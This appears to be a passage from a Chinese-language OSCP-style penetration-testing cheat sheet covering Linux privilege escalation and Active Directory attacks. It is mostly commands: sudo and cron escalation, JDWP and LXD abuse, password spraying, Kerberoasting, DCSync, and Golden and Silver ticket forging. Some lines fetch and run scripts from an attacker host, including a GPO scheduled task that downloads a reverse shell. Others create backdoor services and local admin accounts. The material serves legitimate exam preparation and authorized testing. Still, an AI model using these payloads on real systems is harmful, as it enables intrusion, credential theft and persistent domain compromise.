找到帳密或 hash 後，立即回測 SMB、WinRM、RDP、Web、DB；若只拿到 local Administrator，使用 `--local-auth` 或 `./administrator` 形式，不要誤當成 domain credential。

### Linux 權限提升 (Linux Privilege Escalation)

與 Windows 類似，取得 Linux Shell 後的目標是透過枚舉發現系統弱點，進而提升至 root 權限。

#### Linux 1. 自動化枚舉腳本 (Automated Enumeration Scripts)
- **linPEAS**: 最推薦的腳本，資訊完整且用顏色標示重點，能快速發現提權路徑。
  ```bash
  # 從攻擊機下載並直接執行
  curl -L http://<ATTACKER_IP>/linpeas.sh | sh
  ```
  > **應仔細檢查所有紅字，甚至非紅字細節**。
- **LinEnum**: 另一個經典的 Shell 腳本，會生成報告，方便離線分析。
  ```bash
  ./LinEnum.sh -r report.txt
  ```
- **unix-privesc-check**: 檢查項目非常詳細，但輸出結果較為雜亂，需要耐心分析。
  ```bash
  ./unix-privesc-check standard
  ```

#### 2. 核心與手動檢查 (Core & Manual Checks)

- **系統與核心版本 (Kernel Exploits)**: 這是首要檢查項目，但也是最後手段 (因為可能造成系統不穩定)。
  ```bash
  uname -a
  cat /etc/os-release
  ```
  > 根據輸出的核心版本 (如 `Linux ubuntu 5.4.0-42-generic`)，使用 `searchsploit` 尋找對應的漏洞。著名漏洞如 Dirty Cow, Dirty Pipe, PwnKit (pkexec), Looney Tunables (ld.so)。

- **Sudo 權限 (Sudo Abuse)**: 檢查目前使用者能用 `sudo` 執行哪些指令。
  ```bash
  sudo -l
  ```
  > 如果發現可以免密碼執行如 `find`, `nmap`, `vim`, `cp`, `awk` 等指令，請立刻到 [GTFOBins](https://gtfobins.github.io/) 網站查詢提權方法。例如：
  > - **(ALL : ALL) ALL**: 直接 `sudo su` 或 `sudo /bin/bash`。
  > - **vim**: `sudo vim` -> `:set shell=/bin/bash` -> `:shell`。
  > - **find**: `sudo find . -exec /bin/bash -p \; -quit`。

- **SUID/GUID 檔案 (SUID/GUID Abuse)**: 尋找設定了 SUID/GUID 權限的執行檔。這些檔案在執行時會以檔案擁有者/群組 (通常是 root) 的權限運行。
  ```bash
  find / -type f -perm -4000 2>/dev/null  # 尋找 SUID 檔案
  find / -type f -perm -2000 2>/dev/null  # 尋找 GUID 檔案
  ```
  > 同樣地，在 [GTFOBins](https://gtfobins.github.io/) 檢查這些檔案是否有已知的提權方式。

- **Capabilities**: 檢查檔案是否被賦予了不尋常的 Linux Capabilities。
  ```bash
  /sbin/getcap -r / 2>/dev/null
  ```
  > 例如，如果 `tar` 有 `cap_dac_read_search+ep`，代表它可以讀取系統上任何檔案，包括 `/etc/shadow`。

- **Cron Jobs (排程任務)**: 檢查是否有以 root 權限執行且我們可以修改的腳本。
  ```bash
  grep "CRON" /var/log/syslog  # 或 /var/log/cron
  ls -la /etc/cron.*
  cat /etc/crontab
  ```

- **可寫入的檔案與目錄**: 檢查 `/etc/passwd`, `/etc/shadow`, `/etc/sudoers` 是否可寫。

#### 2.5 Linux 高頻提權路徑：先看設定與憑證，再看 kernel

**A. `sudo` 與 GTFOBins**

```bash
sudo -l
```

先處理免密的 `ALL` 或可 shell escape 的 binary（例如 `vim`、`find`、`awk`、`nmap`、`openvpn`），再查 [GTFOBins](https://gtfobins.github.io/)。`sudo` 規則若限制了參數，必須確認實際允許的命令列是否仍能載入 script、執行子程序或讀寫任意檔案。

以你在 Medtech 遇到的 OpenVPN 路徑為例，只有在 `sudo -l` 明確允許 `openvpn` 且參數未被 wrapper 鎖死時才測試：

```bash
sudo openvpn --dev null --script-security 2 --up '/bin/sh -s'
```

**B. Cron / wildcard / 可寫工作目錄**

```bash
cat /etc/crontab
find /etc/cron* -maxdepth 2 -type f -ls 2>/dev/null
grep -R "CRON" /var/log/syslog /var/log/cron 2>/dev/null
```

確認「誰執行、多久執行、工作目錄與腳本誰可寫」後才利用。若 root job 在攻擊者可寫目錄執行 `tar ... *`，可測試 wildcard option injection：

```bash
printf '#!/bin/sh\n/bin/bash -c "id > /tmp/cron-id"\n' > privesc.sh
chmod +x privesc.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh privesc.sh'
```

這類 payload 必須依實際 cron 命令、目前工作目錄與 `tar` 版本調整；不要只看到 `cron` 就盲目建立檔案。

**C. 憑證、SSH key、binary 與應用程式設定**

```bash
grep -RniE 'pass(word)?|pwd|secret|token|api[_-]?key' /var/www /opt /home 2>/dev/null
find /home /opt /var/www -type f \( -name 'id_rsa' -o -name '*.conf' -o -name '*.ini' -o -name '*.bak' \) 2>/dev/null
strings /path/to/suspect_binary | grep -iE 'pass|pwd|user|admin'
```

找到明文帳密、私鑰或 hash 後，立即回測 SSH、Web、DB、SMB/WinRM；私鑰要先 `chmod 600`，有 passphrase 才轉 `ssh2john` 破解。

**D. 特殊服務與 kernel 的順序**

- localhost-only 的 JDWP、管理介面或 DB：先用 port forward，再從 Kali 使用熟悉工具。
- `docker` / `lxd` 群組、SUID、capabilities、可寫服務與 PATH 先處理。
- Kernel exploit 是最後手段；先確認版本、架構、patch 狀態與 PoC 是否會破壞目標。

#### 3. JDWP 未驗證除錯介面利用

JDWP（Java Debug Wire Protocol）是 Java 遠端除錯介面。若能連上未受保護的 JDWP listener，通常可透過 JVM 執行系統命令，並繼承 Java process 的權限。

##### 發現與判讀

```bash
ps auxwwf
ps -efww | grep -iE 'java|jdwp|dt_socket|xrunjdwp'
ss -lntp
tr '\0' ' ' < /proc/<PID>/cmdline; echo
```

關鍵啟動參數：

```text
-agentlib:jdwp=transport=dt_socket,server=y,suspend=n,address=127.0.0.1:8000
-Xrunjdwp:transport=dt_socket,server=y,suspend=n,address=8000
```

- `transport=dt_socket` + `server=y`：JVM 正透過 TCP 等待 debugger。
- `address`：JDWP 的監聽位置；只綁 localhost 時，依[第 9 章](#sec-9)建立轉發。
- process owner：決定成功利用後的命令權限；高權限 JVM 可成為提權路徑。
- 必須能連到 listener；低權限使用者看不到 `ss -p` 的 process 資訊時，應與 Java command line 交叉比對。

##### 利用

`jdwp-shellifier` 需要 Python 2。不帶 `--cmd` 可先確認 JDWP：

```bash
git clone https://github.com/IOActive/jdwp-shellifier.git
cd jdwp-shellifier
python2 jdwp-shellifier.py -t <JDWP_HOST> -p <JDWP_PORT>
python2 jdwp-shellifier.py -t <JDWP_HOST> -p <JDWP_PORT> --cmd "<COMMAND>"
```

命令輸出不一定回顯。可先在目標放置 callback script，再透過 JDWP 執行：

```bash
chmod +x /tmp/callback.sh
rlwrap nc -lvnp <CALLBACK_PORT>
python2 jdwp-shellifier.py -t <JDWP_HOST> -p <JDWP_PORT> --cmd "/tmp/callback.sh"
```

- shellifier 需等待 breakpoint 被觸發；預設為 `java.net.ServerSocket.accept`。必要時對 Java 服務送出 request，或用 `--break-on <CLASS.METHOD>` 更換 method。
- `Runtime.exec()` 不會可靠處理 `>`, `&`, pipe 等 shell 語法；複雜 payload 應先寫入 script 再執行。

#### 4. LXD/LXC 容器提權
如果使用者屬於 `lxd` 或 `docker` 群組，通常可以利用容器掛載主機根目錄的方式提權。

1. **檢查群組**: `id`
2. **攻擊流程 (LXD)**:
   a. **攻擊機準備**: 下載 [build-alpine](https://github.com/saghul/lxd-alpine-builder) 腳本並執行，產生 alpine image。
      ```bash
      git clone https://github.com/saghul/lxd-alpine-builder.git
      cd lxd-alpine-builder
      ./build-alpine
      ```
   b. **傳輸 image**: 將產生的 `alpine-*.tar.gz` 傳到目標機器。
   c. **目標機器操作**:
      ```bash
      # 導入映像檔
      lxc image import ./alpine-*.tar.gz --alias my-image
      # 初始化容器，並設定為特權模式
      lxc init my-image privesc -c security.privileged=true
      # 掛載主機根目錄到容器的 /mnt/root
      lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
      # 啟動容器並進入
      lxc start privesc
      lxc exec privesc /bin/sh
      # 現在你在容器內，/mnt/root 就是主機的根目錄
      # 你可以修改 /mnt/root/etc/passwd, /mnt/root/etc/sudoers 或新增 SSH key
      ```

<a id="sec-7"></a>

## 7. Active Directory 滲透

Active Directory (AD) 是 Windows 網域環境的核心。滲透 AD 的目標通常是取得最高權限的「網域管理員」(Domain Admin)。整個攻擊鏈圍繞著：枚舉 -> 初始立足 -> 橫向移動 -> 權限提升 -> 最終取得網域控制權。

### 7.0 AD 題組快速流程：先確認路徑，再深入枚舉

> AD 題組通常是 assumed breach：題目給的帳密不是「已完成」，而是用來判斷網域、服務、權限邊界與下一個落點。每得到一組新 credentials，都要回測合理的主機與協議。

#### A. 0–10 分鐘：建立 AD 身分與連線基線

```bash
# 先確認 DC、domain、hostname 與 DNS
nmap -p 53,88,135,139,389,445,464,636,3268,3269 <DC_OR_TARGET>
dig @<DC_IP> <DOMAIN>
echo '<DC_IP> <DC_HOSTNAME>.<DOMAIN> <DC_HOSTNAME>' | sudo tee -a /etc/hosts
sudo ntpdate -u <DC_IP>
```

```bash
# 題目給的帳密：先測 SMB、shares、WinRM，再決定是否拿 shell
nxc smb <DC_OR_TARGETS> -u <USER> -p '<PASSWORD>' -d '<DOMAIN>' --continue-on-success
nxc smb <TARGETS> -u <USER> -p '<PASSWORD>' -d '<DOMAIN>' --shares
nxc winrm <TARGETS> -u <USER> -p '<PASSWORD>' -d '<DOMAIN>' --continue-on-success
```

- `SMB [+]` 只代表驗證成功；`Pwn3d!` 通常代表具備遠端管理/本機 admin 條件，仍要用 WinRM、WMI 或 SMB execution 驗證。
- Domain account 與 local account 要分開記錄；同一個 username 不代表同一個 security context。
- Kerberos、LDAP、WinRM 出錯時先查 DNS、hostname/FQDN 與時間，不要先換一堆 exploit。

#### B. Credential decision card

| 手上的資料 | 可以做什麼 | 不要誤用 |
| :--- | :--- | :--- |
| Domain 明文密碼 | SMB / WinRM / RDP / LDAP / DB credential stuffing | 不要只測一台主機 |
| Local 明文密碼 | `<HOST>\\<USER>`、`./<USER>`、`--local-auth` | 不要直接當成 domain credential |
| NTLM hash | PtH：SMB、WinRM、Impacket、NetExec | 先確認帳號對目標的權限 |
| Net-NTLMv2 | 離線破解；依規則只處理 direct auth capture | 不能直接 PtH；不得 poisoning/relay |
| DCC2 / MSCache | 離線破解、確認曾登入過的網域帳號 | 不能直接 PtH |
| SPN account | Kerberoast，離線破解 TGS | 不要把所有 SPN 都當成可直接登入 |
| `DONT_REQ_PREAUTH` | AS-REP roast | `KDC_ERR_PREAUTH_REQUIRED` 通常代表該帳號不適用 |

#### C. AD 最短攻擊迴圈

1. 題目帳密 → SMB / shares / WinRM / RDP 驗證。
2. 有網域使用者 → users、groups、computers、shares、SPN、sessions。
3. 有明文或 hash → 回測所有目標，標記 local admin、WinRM、RDP、可讀 share。
4. 有本機 admin shell → 優先 `secretsdump` / LSASS / SAM / LSA secrets，回收下一組 credentials。
5. 有 SPN 或 AS-REP 目標 → roast、離線破解、回測明文。
6. 有 ACL / GPO 線索 → 先確認「誰能改什麼物件」，再執行最小變更。
7. 有 DA 或複寫權限 → DCSync 收尾；拿到 proof 後先留證，不要先做持久化。

#### D. BloodHound / ACL 快速判讀

只把 BloodHound 當成「回答下一步」的工具，不要只開圖觀看。優先搜尋：

| Finding | 下一步問題 |
| :--- | :--- |
| `AdminTo` / `CanPSRemote` / `CanRDP` | 我目前帳號能去哪台主機？哪台有高權使用者 session？ |
| `HasSession` | 哪台機器可能有高價值帳號登入？我是否能取得 local admin？ |
| `GenericAll` / `GenericWrite` / `WriteDacl` / `AddMember` | 我能修改哪個 user、group 或 computer？修改後能否形成可驗證的路徑？ |
| 可寫 GPO / SYSVOL | 哪台主機會套用 GPO？使用最小化的 local admin 或 scheduled task abuse |
| `DCSync` / replication rights | 是否已具備 DCSync 前提？若是，直接 dump 目標帳號而非繼續找低價值路徑 |

每條路徑都要記下：`Source account → Right / edge → Target object → Command → New access`。這會直接變成 SysReptor finding 的攻擊鏈敘述。

#### E. AD 卡住時的切換規則

- Roasting 沒結果：改查 password reuse、shares、GPP、ACL、sessions、local admin。
- SMB 驗證成功但不能執行：改試 WinRM、WMI、RDP、可讀 share；不要把 `Pwn3d!` 以外的成功誤判成 admin。
- 有 local admin 但 dump 失敗：改用 `reg save` + offline `secretsdump`，或從另一台有高價值登入的主機取得 credentials。
- BloodHound 沒有明顯路徑：確認 collection method、DNS、domain context 與資料是否真的載入，再回到原生枚舉。
- Kerberos 錯誤：依序檢查時間、FQDN、`/etc/hosts`、DC IP、帳號格式。

### 1. AD 枚舉 (Active Directory Enumeration)

#### A. 原生指令 (Living off the Land)
在已加入網域的主機上，可直接使用內建指令收集資訊，這是最隱蔽的方式。
```powershell
# 查詢目前登入的網域與使用者
net config workstation

# 查詢網域控制器 (DC)
nltest /dclist:<DOMAIN>

# 查詢使用者與群組
net user /domain
net user <USERNAME> /domain
net group /domain
net group "Domain Admins" /domain

# 查詢特定服務的 SPN (不需外部工具)
setspn -L <SERVICE-NAME>

# 列出 GPO
Get-GPO -All
# 確認目標使用者對 GPO (GUID) 的權限
Get-GPPermission -Guid <ID> -TargetType User -TargetName '<USER>'
```

#### B. PowerView (PowerSploit 的一部分)
PowerView 是最強大的 AD 枚舉 PowerShell 腳本之一。
```powershell
powershell -ep bypass
Import-Module .\PowerView.ps1

# 獲取基本網域物件資訊
Get-NetDomain           # 取得目前網域資訊
Get-NetDomainController # 取得網域控制器
Get-NetUser             # 取得所有使用者 (可搭配 | select samaccountname, description)
Get-NetComputer | select operatingsystem # 取得所有電腦及其作業系統版本
Get-NetGroup            # 取得所有群組
Get-NetGPO              # 取得所有群組原則物件 (GPO)

# 權限與 ACL 枚舉
Get-ObjectAcl -Identity <USERNAME> # 獲取特定使用者的存取控制列表 (ACE)
Convert-SidToName <SID>           # 將 SID 轉換為可讀名稱
# 過濾具有 GenericAll 權限的物件 (極高價值)
Get-ObjectAcl -Identity "Management Department" | ? {$_.ActiveDirectoryRights -eq "GenericAll"} | select SecurityIdentifier,ActiveDirectoryRights

# 尋找高權限目標與攻擊路徑
Find-LocalAdminAccess   # 在網域中尋找目前使用者有本地管理員權限的機器 (非常實用)
Get-NetSession -ComputerName <COMPUTER-NAME> # 確認該機器上是否有活動會話 (確認 Admin 權限)
Get-NetLoggedon         # 尋找指定主機上登入的使用者
Get-ObjectAcl -Identity "Domain Admins" -ResolveGUIDs # 查看能修改 Domain Admins 群組的權限

# 服務與共享枚舉
Get-NetUser -SPN | select samaccountname,serviceprincipalname # 枚舉所有帶 SPN 的使用者 (Kerberoasting 目標)
Find-DomainShare        # 尋找網域內的共享資料夾

# 將自己加入目標群組
Add-DomainGroupMember -Identity "TargetGroup" -Members "YourUser"

# 找看看有沒有任何 GPO 是「所有人都能改 」
Get-NetGPO | Get-DomainObjectAcl -ResolveGUIDs | ? { 
    $_.SecurityIdentifier -eq "S-1-5-11" -and # Authenticated Users，可改 SID
    $_.ActiveDirectoryRights -match "Write|FullControl|GenericAll" 
} | Select-Object 
    @{Name="GPO_Name";Expression={(Get-NetGPO -ADSPath $_.ObjectDN).DisplayName}}, 
    @{Name="User_Name";Expression={Convert-SidToName $_.SecurityIdentifier}},
    ActiveDirectoryRights
```

#### C. 其他枚舉工具
- **PsLoggedon (Sysinternals)**: 檢查遠端系統上的活動會話 (需具備相應權限)。
  ```powershell
  .\PsLoggedon.exe \\<COMPUTER-NAME>
  ```
- **GPP 解密 (Linux)**: 若在共享資料夾或 SYSVOL 中發現加密的 `Groups.xml` 憑證，使用此工具解密。
  ```bash
  gpp-decrypt <ENCRYPTED_PASSWORD_HASH>
  ```

#### D. BloodHound & SharpHound
BloodHound 是 AD 安全的標準視覺化分析工具，能清楚呈現複雜的 AD 權限關係，快速找出攻擊路徑。

1.  **資料收集 (SharpHound)**: 在目標網域中的任一主機上執行 SharpHound 收集資料。
    ```powershell
    # PowerShell 版本
    . .\SharpHound.ps1 (Import-Module .\SharpHound.ps1)
    Invoke-BloodHound -CollectionMethod All -Domain <your.domain> -ZipFileName loot.zip
    
    # 執行檔版本
    SharpHound.exe --collectionmethod All --domain <your.domain> --zipfilename loot.zip
    ```
    > **注意版本相容性**：若 BloodHound 版本為 v4.3.1，則必須使用對應的 SharpHound v4.3.1，否則導入 JSON 時可能會卡在 0%。

2.  **資料分析 (BloodHound)**: 將產生的 `loot.zip` 拖曳至本機的 BloodHound GUI 中。
    - **啟動 BloodHound**: 先啟動 `neo4j console` 資料庫，再啟動 `bloodhound` 主程式。
    - **常用內建查詢 (Queries)**:
        - `Find Shortest Paths to Domain Admins` (尋找通往網域管理員的最短路徑)
        - `Find all Kerberoastable Users` (尋找所有可被 Kerberoast 的帳戶)
        - 在搜尋框輸入使用者或群組名稱，右鍵點擊 `Mark as High Value Target` 進行分析。
    - **常用原生查詢 (Raw Cypher Queries)**:
        - 列出所有電腦: `MATCH(m:Computer) RETURN m`
        - 列出所有使用者: `MATCH(m:User) RETURN m`
        - 尋找活動會話並關聯至電腦: `MATCH p = (c:Computer)-[:HasSession]->(m:User) RETURN p`
    - 關閉 BloodHound
        - `sudo pkill -f bhapi; sudo pkill -f bloodhound; sudo neo4j stop`

#### E. GPO Abuse / SharpGPOAbuse
- 工具: `SharpGPOAbuse.exe`
- 目的: 利用可寫入的 GPO 或 SYSVOL 權限，透過 Group Policy Preferences 進行本地管理員帳號建立、加入本地 admin 群組、排程任務/服務注入等提權與持久化。
- 前提:
  - 已在網域環境內，且目標帳號擁有修改 GPO 的權限
  - 或可讀寫 `\\<DOMAIN>\\SYSVOL\\<DOMAIN>\\Policies\\<GPO_GUID>\\Machine\\Preferences\\...`
- 核心流程:
  1. **枚舉可寫入 GPO**:
     - `Get-NetGPO | Get-DomainObjectAcl -ResolveGUIDs`
     - `Get-DomainObjectAcl -Identity <GPO_GUID> | ? { $_.ActiveDirectoryRights -match 'Write|GenericWrite|Modify' }`
  2. **定位 SYSVOL 中的 GPO 物件**:
     - `\\<DOMAIN>\\SYSVOL\\<DOMAIN>\\Policies\\<GPO_GUID>\\Machine\\Preferences\\Groups\\Groups.xml`
     - `\\<DOMAIN>\\SYSVOL\\<DOMAIN>\\Policies\\<GPO_GUID>\\Machine\\Preferences\\ScheduledTasks\\ScheduledTasks.xml`
  3. **使用 SharpGPOAbuse 寫入惡意設定**:
     - 新增本地使用者並加入 `Administrators`
     - 建立排程任務 / 服務執行任意指令
  4. **觸發 GPO 套用**:
     - `gpupdate /force`
     - 或等待下一次 GPO 更新
- 常見指令範例:
  - 檢查參數與用法:
    `SharpGPOAbuse.exe --help`
  - 建立本地 admin 帳號:
    `SharpGPOAbuse.exe --gpo-id <GPO_GUID> --create-local-user pwned --password 'P@ssw0rd!' --add-to-group Administrators`
  - 透過 AddLocalAdmin 直接新增本地管理員:
    `.\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount charlotte --GPOName "Default Domain Policy"`
  - 直接將使用者加入本地 Administrators:
    `SharpGPOAbuse.exe --gpo-id <GPO_GUID> --add-user-to-group '<DOMAIN>\\<USERNAME>' --group Administrators`
  - 建立排程任務執行反向 shell:
    `SharpGPOAbuse.exe --gpo-id <GPO_GUID> --create-scheduled-task Updater --command 'powershell -NoP -NonI -W Hidden -Exec Bypass -c "IEX(New-Object Net.WebClient).DownloadString(\'http://<ATTACKER_IP>/shell.ps1\')"' --trigger AtStartup`
  - 建立服務執行惡意命令:
    `SharpGPOAbuse.exe --gpo-id <GPO_GUID> --create-service Backdoor --binary 'C:\Windows\System32\cmd.exe' --arguments '/c whoami > C:\Windows\Temp\pwned.txt'`
- 常見結果:
  - 取得目標主機 local admin / SYSTEM 權限
  - 取得持久化後門或 GPO 注入執行環境
- 防禦重點:
  - 嚴格限制 GPO / SYSVOL 寫入 ACL
  - 監控 GPO XML 變更與非預期 GPO 權限
  - 避免將寫入 GPO 權限授予非管理者群組

### 2. AD 驗證攻擊 (Authentication Attacks)

#### A. Password Spraying (密碼噴灑)
使用一兩個常見密碼 (如 `Password123`, `Spring2024!`) 嘗試登入所有網域使用者，以避免因多次猜測單一帳號密碼而導致帳號鎖定。
- **CrackMapExec (CME)**:
  - NetExec (nxc) 是 CrackMapExec 的繼任者
  ```bash
  nxc smb 192.168.50.1-10 -u users.txt -p 'Password123!' -d <DOMAIN> --continue-on-success
  ```
- **kerbrute**:
  ```bash
  kerbrute passwordspray -d <DOMAIN> domain_users.txt <PASSWORD>
  ```
- **DomainPasswordSpray.ps1**:
  ```powershell
  .\Spray-Passwords.ps1 -Password 'Password123!' -Domain <DOMAIN>
  ```

#### B. AS-REP Roasting
針對 AD 中設定了 `Do not require Kerberos preauthentication` (不需要 Kerberos 預先驗證) 的使用者。任何攻擊者都可以偽裝成該使用者向 KDC 請求第一階段的票據 (TGT)，而 KDC 會直接發送一個用該使用者 NTLM Hash 加密的 TGT。我們可以離線爆破這個 Hash。

1.  **尋找並請求票據 (impacket)**:
    ```bash
    impacket-GetNPUsers -dc-ip <IP-DC> -request -outputfile asreproast.hashes <DOMAIN>/<AUTH_USER>:<AUTH_PASS>
    ```
2.  **尋找並請求票據 (Rubeus)**:
    ```powershell
    .\Rubeus.exe asreproast /nowrap /format:hashcat /outfile:asreproast.hashes
    ```
3.  **破解 Hash (Hashcat)**:
    ```bash
    hashcat -m 18200 asreproast.hashes wordlist.txt
    ```

#### C. Kerberoasting
針對註冊了「服務主要名稱」(Service Principal Name, SPN) 的使用者或電腦帳號。任何已認證的網域使用者都可以向 KDC 請求這些服務的服務票據 (TGS)。TGS 是用服務帳號自身的 NTLM Hash 加密的，因此我們可以離線爆破它。

1.  **尋找並請求票據 (impacket)**:
    ```bash
    impacket-GetUserSPNs <DOMAIN>/<AUTH_USER>:<AUTH_PASS> -request -dc-ip <DC_IP> -outputfile kerberoast.hashes
    ```
2. **尋找並請求票據 (Rubeus)**:
    ```powershell
    .\Rubeus.exe kerberoast /outfile:kerberoast.hashes
    ```
3.  **破解 Hash (Hashcat)**:
    ```bash
    hashcat -m 13100 kerberoast.hashes wordlist.txt
    ```

#### D. DCSync 攻擊 (高權限後)
> 前提：已取得 Domain Admin、Administrators，或具 AD 複寫 ACL 的帳號。

- **原理**: 利用 Directory Replication Service (DRS) 遠端協定，模擬成一個網域控制器 (DC) 向另一個 DC 請求帳號密碼數據（同步）。這不需要在 DC 上執行任何程式碼，只要擁有 `DS-Replication-Get-Changes` 與 `DS-Replication-Get-Changes-All` 權限（通常是 Domain Admins 或 Administrators）。
- **Mimikatz (Windows)**:
  ```powershell
  # 獲取特定使用者的 Hash (例如 krbtgt 或 Administrator)
  mimikatz # lsadump::dcsync /domain:<DOMAIN> /user:<USER>
  ```
- **Impacket (Linux)**:
  ```bash
  # 遠端 dump 所有帳號 Hash
  impacket-secretsdump -just-dc <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>
  
  # 只獲取特定使用者
  impacket-secretsdump -just-dc-user <TARGET_USER> <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>
  ```

#### E. Golden / Silver Ticket（低優先：只在明確 objective / 路徑需要時）
> Golden Ticket 與 Silver Ticket 偏後滲透/持久化；OSCP 考場通常不是必要路線。練習時重點是理解前提、SID/SPN/hostname 與 Kerberos ccache/kirbi 的用法。

**共同準備**
- 先取得 domain SID、domain FQDN、目標 hostname/FQDN；Kerberos 工具通常不要只用 IP。
- Linux 用 `.ccache`：`export KRB5CCNAME=<ticket>.ccache` 後搭配 Impacket `-k -no-pass`。
- Windows 用 `.kirbi`：Mimikatz `kerberos::ptt <ticket.kirbi>` 注入，再用 `klist` 驗證。

```bash
# 查 domain SID；也可從 secretsdump / BloodHound / whoami /user 結果推得
impacket-lookupsid '<DOMAIN>/<USER>:<PASSWORD>@<DC_IP>'

# Kerberos 依賴時間與名稱解析
sudo ntpdate -u <DC_IP>
echo '<DC_IP> <DC_HOSTNAME>.<DOMAIN> <DC_HOSTNAME>' | sudo tee -a /etc/hosts
```

**Golden Ticket**
- **前提**：已取得 `krbtgt` 的 NTLM hash 或 AES key，通常來自 DCSync / NTDS dump。
- **效果**：偽造任意使用者的 TGT，可再向 KDC 換取多種服務的 TGS；影響整個 domain。
- **Impacket ticketer**：
  ```bash
  # 用 krbtgt NTLM hash 產生 Administrator.ccache
  impacket-ticketer -nthash <KRBTGT_NTLM_HASH> -domain-sid <DOMAIN_SID> -domain <DOMAIN_FQDN> Administrator
  export KRB5CCNAME=Administrator.ccache

  # 用 Kerberos 模式驗證；目標要用 hostname/FQDN
  impacket-wmiexec -k -no-pass <TARGET_HOSTNAME>.<DOMAIN_FQDN>
  impacket-psexec -k -no-pass <TARGET_HOSTNAME>.<DOMAIN_FQDN>
  ```
- **Mimikatz**：
  ```powershell
  mimikatz # kerberos::golden /user:Administrator /domain:<DOMAIN_FQDN> /sid:<DOMAIN_SID> /krbtgt:<KRBTGT_NTLM_HASH> /ptt
  mimikatz # kerberos::list
  ```

**Silver Ticket**
- **前提**：已取得「特定服務帳號」或「目標機器帳號」的 NTLM hash/AES key，例如 `HOST$`、`MSSQLSvc`、`cifs` 對應帳號。
- **效果**：直接偽造某一個 SPN 的 TGS，通常不需要找 KDC 驗證；範圍只限指定服務與主機。
- **常見 SPN**：
  - SMB/Admin share：`cifs/<HOSTNAME>.<DOMAIN>`
  - WMI/PsExec 常牽涉：`HOST/<HOSTNAME>.<DOMAIN>`、`cifs/<HOSTNAME>.<DOMAIN>`
  - MSSQL：`MSSQLSvc/<HOSTNAME>.<DOMAIN>:1433`
- **Impacket ticketer**：
  ```bash
  # 針對 CIFS 服務偽造 silver ticket
  impacket-ticketer -nthash <SERVICE_OR_MACHINE_NTLM_HASH> -domain-sid <DOMAIN_SID> -domain <DOMAIN_FQDN> -spn cifs/<TARGET_HOSTNAME>.<DOMAIN_FQDN> Administrator
  export KRB5CCNAME=Administrator.ccache

  # 只能打該 ticket 對應的服務/主機
  impacket-smbclient -k -no-pass <TARGET_HOSTNAME>.<DOMAIN_FQDN>
  impacket-psexec -k -no-pass <TARGET_HOSTNAME>.<DOMAIN_FQDN>
  ```
- **Mimikatz**：
  ```powershell
  mimikatz # kerberos::golden /user:Administrator /domain:<DOMAIN_FQDN> /sid:<DOMAIN_SID> /target:<TARGET_HOSTNAME>.<DOMAIN_FQDN> /service:cifs /rc4:<SERVICE_OR_MACHINE_NTLM_HASH> /ptt
  mimikatz # kerberos::list
  ```

排查重點：
- `KRB_AP_ERR_SKEW`：時間不同步；同步 Kali/Windows 與 DC 時間。
- `KDC_ERR_S_PRINCIPAL_UNKNOWN` 或連線失敗：SPN、hostname/FQDN 或 `/etc/hosts` 錯。
- Golden Ticket 需要正確 `krbtgt` key；Silver Ticket 需要正確服務/機器帳號 key，不能拿一般使用者 hash 亂套。
- Ticket 注入後仍沒權限：偽造的使用者、群組 RID、服務種類或目標主機不對；先用 `klist` 確認票據內容。

#### F. LLMNR/NBT-NS Poisoning & NTLM Relay
> 考試狀態：spoofing/poisoning 禁止。

- **Direct auth capture**: 回第 5 章「Net-NTLMv2 Capture 與破解」處理；不要啟用 poisoning。
- **合規路線**: SMB/LDAP/WinRM 枚舉、密碼噴灑、憑證重用、BloodHound/ACL 路徑、Kerberoasting/AS-REP Roasting。

#### G. Delegation 攻擊（低優先：只在明確 ACL / 路徑需要時）
Kerberos 委派是 Windows 網域中常見的功能配置，但若使用不當會成為攻擊點。

**1. Unconstrained Delegation（無限制委派）**
- **原理**：如果一個帳號被標記為 `TRUSTED_FOR_DELEGATION`，它可以使用該使用者的 TGT 向任何服務請求服務票據（TGS）。攻擊者若控制該帳號，可以冒充任何使用者訪問任意服務。
- **風險**：極高。若 Domain Admin 連接到一個配置了 Unconstrained Delegation 的機器，其 TGT 會被快取，攻擊者可以竊取並重用該 TGT。
- **檢測**：
  ```powershell
  # 找出所有配置了 Unconstrained Delegation 的帳號
  Get-ADUser -Filter {TrustedForDelegation -eq $true} | select samaccountname
  
  # 使用 PowerView
  Get-NetUser -Unconstrained | select samaccountname
  ```
- **利用步驟**：
  1. 在 Unconstrained Delegation 帳號所在機器上執行 Mimikatz，監聽 TGT。
  2. 誘騙或強制 Domain Admin（或其他高權限帳號）連接該機器（如訪問 SMB 共享、LDAP 查詢）。
  3. Mimikatz 監聽到 TGT 後導出。
  4. 將 TGT 注入當前會話，冒充該使用者。
  ```powershell
  # Mimikatz 監聽 TGT（需 SYSTEM 權限）
  mimikatz # privilege::debug
  mimikatz # sekurlsa::tickets /export
  
  # 之後注入票據
  mimikatz # kerberos::ptt <exported_ticket.kirbi>
  ```

**2. Constrained Delegation（受限委派）**
- **原理**：相比 Unconstrained，此方式限制了委派的範圍。被標記為 Constrained Delegation 的帳號只能代表使用者訪問「指定的服務」（透過 SPN）。
- **風險**：相對較低，但仍有漏洞（Protocol Transition）。
- **檢測**：
  ```powershell
  # 找出設置了 Constrained Delegation 的帳號及其允許的服務
  Get-ADUser -Filter {msDS-AllowedToDelegateTo -like "*"} | select samaccountname, msDS-AllowedToDelegateTo
  
  # 使用 PowerView
  Get-NetUser -AllowDelegation | select samaccountname, allowedtodelegateto
  ```
- **利用場景**：
  - 若該帳號允許代表用戶存取 "ldap/DC"，攻擊者可以請求 LDAP 服務票據並進行 DCSync 攻擊。
  - 可利用 Rubeus 或 impacket 的相關工具進行漏洞利用。

**3. Resource-Based Constrained Delegation (RBCD)**
- **原理**：與 Constrained Delegation 相反，RBCD 允許「目標服務」定義誰可以代表使用者訪問它，而不是由客戶端帳號定義。這提供了更精細的控制，但若使用不當亦會成為漏洞。
- **風險**：需要目標機器對 AD 有寫入權限，較難利用但影響深遠。
- **檢測與利用**：通常需要 `rbcd` 或 `Impacket` 中的相關工具。

**補充：Delegation 測試清單**
- [ ] 枚舉所有 Unconstrained Delegation 帳號
- [ ] 檢查 Domain Admin 或其他高權限帳號是否存在登錄到 Unconstrained 機器的可能
- [ ] 列舉 Constrained Delegation 配置，檢查是否有 Protocol Transition
